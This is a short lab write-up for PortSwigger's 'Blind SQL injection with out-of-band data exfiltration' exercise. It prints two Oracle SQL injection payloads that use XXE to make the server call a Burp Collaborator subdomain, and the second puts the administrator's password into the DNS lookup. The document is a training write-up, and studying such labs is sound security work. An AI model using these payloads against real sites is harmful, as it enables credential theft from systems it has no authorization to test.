[Lab: Blind SQL injection with out-of-band data exfiltration](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration)  


## Goal
Understand how to extract the administrator's password using OAST and XXE.

## Step-by-Step Process

### 1. Understand Burp Collaborator
- The lab contains blind SQL Injection in the `TrackingId` cookie.
- SQL queries execute asynchronously without visible responses.
- Burp Collaborator detects external DNS and HTTP interactions.

### 2. Test the OAST Payload
Use Oracle SQL Injection with XXE to trigger a DNS lookup.

```sql
' || (SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual)--
```

### 3. Understand Password Extraction
Modify the payload to include the administrator's password in the Collaborator domain.

```sql
' || (SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual )--
```

- SQL retrieves the administrator's password.
- The password is added to the Collaborator subdomain.
- A DNS lookup sends the extracted value externally.

### 4. Expected Result
- Send the modified request.
- Click **Poll now** in Burp Collaborator.
- Check DNS/HTTP interactions for the leaked password.
- Use the password to log in as `administrator`.

## Key Takeaways
- Blind SQL Injection using OAST.
- Oracle SQL Injection and XXE.
- DNS-based data exfiltration.
- Burp Collaborator.

## Lab Information
- **Vulnerability:** Blind SQL Injection
- **Attack Type:** Out-of-Band Data Exfiltration
- **Database:** Oracle
- **Injection Point:** TrackingId Cookie
- **Tools:** Burp Suite Professional, Burp Collaborator

**Practical Status:** Not completed — studied theoretically because Burp Suite Professional was unavailable.
